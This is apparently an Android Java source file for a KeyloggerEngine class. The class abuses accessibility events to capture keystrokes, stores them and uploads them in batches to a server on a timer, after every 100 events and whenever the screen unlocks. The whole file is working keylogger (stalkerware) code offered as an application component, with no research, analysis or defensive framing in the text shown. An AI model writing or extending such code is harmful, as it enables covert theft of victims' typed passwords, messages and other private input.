package com.fason.app.engine.keylogger;

import android.content.Context;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;

import com.fason.app.core.utils.Threads;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.ScheduledFuture;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicInteger;

public final class KeyloggerEngine {
    private static final String TAG = "KeyloggerEngine";
    private static final int BATCH_SIZE = 100;
    private static final long SYNC_INTERVAL_MS = 10_000;
    private static final long ACK_TIMEOUT_MS = 15_000;

    public interface SyncSink {

        void emitBatch(@NonNull JSONObject payload);
    }

    private final KeystrokeStore store;
    private final KeyloggerTracker tracker;
    private final ScheduledExecutorService scheduledExec =
            Threads.scheduledDaemon("keylogger-sync");
    private final Handler watchdogHandler = new Handler(Looper.getMainLooper());

    private final AtomicBoolean active = new AtomicBoolean(false);
    private final AtomicBoolean syncInProgress = new AtomicBoolean(false);
    private final AtomicInteger pendingApprox = new AtomicInteger(0);

    private volatile ScheduledFuture<?> syncTask;
    private volatile SyncSink syncSink;
    private volatile Runnable pendingWatchdog;

    public KeyloggerEngine(@NonNull Context ctx) {
        Context appCtx = ctx.getApplicationContext();
        this.store = KeystrokeStore.getInstance(appCtx);
        this.tracker = new KeyloggerTracker(appCtx, store);
    }

    public void setSyncSink(@Nullable SyncSink sink) {
        this.syncSink = sink;
    }

    public boolean isActive() {
        return active.get();
    }

    public void setActive(boolean active) {
        boolean wasActive = this.active.getAndSet(active);
        if (active && !wasActive) {
            startSyncTask();

            scheduledExec.execute(this::syncToServer);
        } else if (!active && wasActive) {
            stopSyncTask();

            scheduledExec.execute(this::syncToServer);
        }
    }

    public int getTotalCount() {
        return store.getTotalCount();
    }

    public int getPendingCount() {
        return store.getUnsyncedCount();
    }

    @NonNull
    public JSONArray fetchAll() {
        return store.getAll(5000, null);
    }

    @NonNull
    public JSONArray fetchByType(@NonNull String eventType) {
        return store.getAll(5000, eventType);
    }

    public void clearBuffer() {
        store.clearAll();
        pendingApprox.set(0);
    }

    public void onAccessibilityEvent(@Nullable AccessibilityEvent event) {
        if (!active.get() || event == null) return;
        try {
            tracker.handleEvent(event);
            int prev = pendingApprox.getAndUpdate(p -> (p + 1) >= BATCH_SIZE ? 0 : p + 1);
            if (prev + 1 >= BATCH_SIZE) {
                scheduledExec.execute(this::syncToServer);
            }
        } catch (Exception e) {
            Log.w(TAG, "event handle failed", e);
        }
    }

    public void onScreenStateChanged(boolean screenOn, boolean locked) {
        try {
            tracker.onScreenStateChanged(screenOn, locked);
        } catch (Exception e) {
            Log.w(TAG, "screen state handle failed", e);
        }
        if (active.get() && screenOn && !locked) {
            scheduledExec.execute(this::syncToServer);
        }
    }

    public void syncToServer() {
        if (!syncInProgress.compareAndSet(false, true)) return;
        final SyncSink sink = this.syncSink;
        if (sink == null) {
            syncInProgress.set(false);
            return;
        }
        try {
            JSONArray batch = store.getUnsynced(BATCH_SIZE);
            if (batch.length() == 0) {
                syncInProgress.set(false);
                return;
            }

            final JSONArray dbIds = new JSONArray();
            JSONArray scrubbed = new JSONArray();
            for (int i = 0; i < batch.length(); i++) {
                try {
                    JSONObject entry = batch.getJSONObject(i);
                    long dbId = entry.optLong("dbId", -1L);
                    if (dbId > 0) dbIds.put(dbId);
                    entry.remove("dbId");
                    scrubbed.put(entry);
                } catch (Exception ignored) {
                }
            }

            JSONObject payload = new JSONObject();
            payload.put("keystrokes", scrubbed);
            payload.put("dbIds", dbIds);
            payload.put("timestamp", System.currentTimeMillis());

            final long startedAt = System.currentTimeMillis();

            final Runnable watchdog =
                    () -> {
                        if (syncInProgress.get()
                                && System.currentTimeMillis() - startedAt >= ACK_TIMEOUT_MS) {
                            Log.w(TAG, "Sync ACK timeout, releasing in-progress flag");
                            syncInProgress.set(false);
                        }
                    };
            pendingWatchdog = watchdog;
            watchdogHandler.postDelayed(watchdog, ACK_TIMEOUT_MS);

            sink.emitBatch(payload);
        } catch (Exception e) {
            Log.w(TAG, "sync failed", e);
            syncInProgress.set(false);
        }
    }

    public void markSynced(@Nullable JSONArray dbIds) {

        Runnable wd = pendingWatchdog;
        if (wd != null) {
            watchdogHandler.removeCallbacks(wd);
            pendingWatchdog = null;
        }
        if (dbIds == null || dbIds.length() == 0) {
            syncInProgress.set(false);
            return;
        }
        try {
            store.markSynced(dbIds);
            int synced = dbIds.length();
            pendingApprox.updateAndGet(p -> Math.max(0, p - synced));
            Log.d(TAG, "Synced " + synced + " entries");
        } catch (Exception e) {
            Log.w(TAG, "markSynced failed", e);
        } finally {
            syncInProgress.set(false);
        }
    }

    public void shutdown() {
        active.set(false);
        stopSyncTask();

        Runnable wd = pendingWatchdog;
        if (wd != null) {
            watchdogHandler.removeCallbacks(wd);
            pendingWatchdog = null;
        }

        try {
            syncToServer();
        } catch (Exception ignored) {
        }
        scheduledExec.shutdownNow();
        try {
            tracker.shutdown();
        } catch (Exception ignored) {
        }
    }

    private void startSyncTask() {
        if (syncTask != null && !syncTask.isDone()) return;
        syncTask =
                scheduledExec.scheduleWithFixedDelay(
                        this::syncToServer,
                        SYNC_INTERVAL_MS,
                        SYNC_INTERVAL_MS,
                        TimeUnit.MILLISECONDS);
    }

    private void stopSyncTask() {
        if (syncTask != null) {
            syncTask.cancel(false);
            syncTask = null;
        }
    }
}
